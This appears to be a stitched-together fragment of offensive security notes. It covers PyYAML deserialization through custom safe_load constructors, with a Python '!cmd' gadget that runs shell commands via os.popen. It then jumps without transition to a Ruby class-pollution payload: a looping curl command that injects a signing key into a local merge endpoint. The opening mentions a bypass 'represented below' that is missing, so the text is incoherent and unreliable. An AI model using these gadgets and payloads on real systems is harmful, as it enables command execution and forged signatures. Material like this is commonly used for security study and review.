In current PyYAML, **`unsafe_load()`** is the intended API for reconstructing arbitrary Python-specific tags. `safe_load()` rejects them, and PyYAML **5.4** moved the remaining arbitrary Python tags out of `FullLoader`, closing the known `python/object/new` bypass represented below.

---

## YAML Deserialization — `safe_load()` can still become a sink with custom constructors

`safe_load()` only protects you from **PyYAML's built-in Python tags**. It does **not** protect you from **application-defined tags** registered on `SafeLoader`.

During code review, grep for:

- `yaml.add_constructor(...)`
- `yaml.add_multi_constructor(...)`
- subclasses of `yaml.YAMLObject`
- `yaml_loader = yaml.SafeLoader`

If the application registers tags like `!ENV`, `!include`, `!func`, or `!cmd`, attacker-controlled YAML may still reach **file reads**, **module imports**, **callable resolution**, or **OS command execution** through the custom constructor logic.

```python
import os
import yaml

def cmd(loader, node):
    return os.popen(loader.construct_scalar(node)).read()

yaml.SafeLoader.add_constructor('!cmd', cmd)
print(yaml.safe_load('result: !cmd "id"'))
```

That is no longer a generic PyYAML bug; it is now an **application gadget**. From an attacker's perspective, it is still a YAML deserialization sink.

---

## **Poisoning Other Classes**

With this payload:

```bash
for i in {1..1000}; do curl -X POST -H "Content-Type: application/json" -d '{"class":{"superclass":{"superclass":{"subclasses":{"sample":{"signing_key":"injected-signing-key"}}}}}}' http://localhost:4567/merge --silent > /dev/null; done
```

It is possible to brute-force the loaded classes until `sample` returns **`KeySigner`**, after which the dynamically installed `signing_key` singleton accessor shadows the original class reader. This approach is noisy: failed guesses may add accessors to unrelated classes, trigger exceptions, or destabilize the worker.
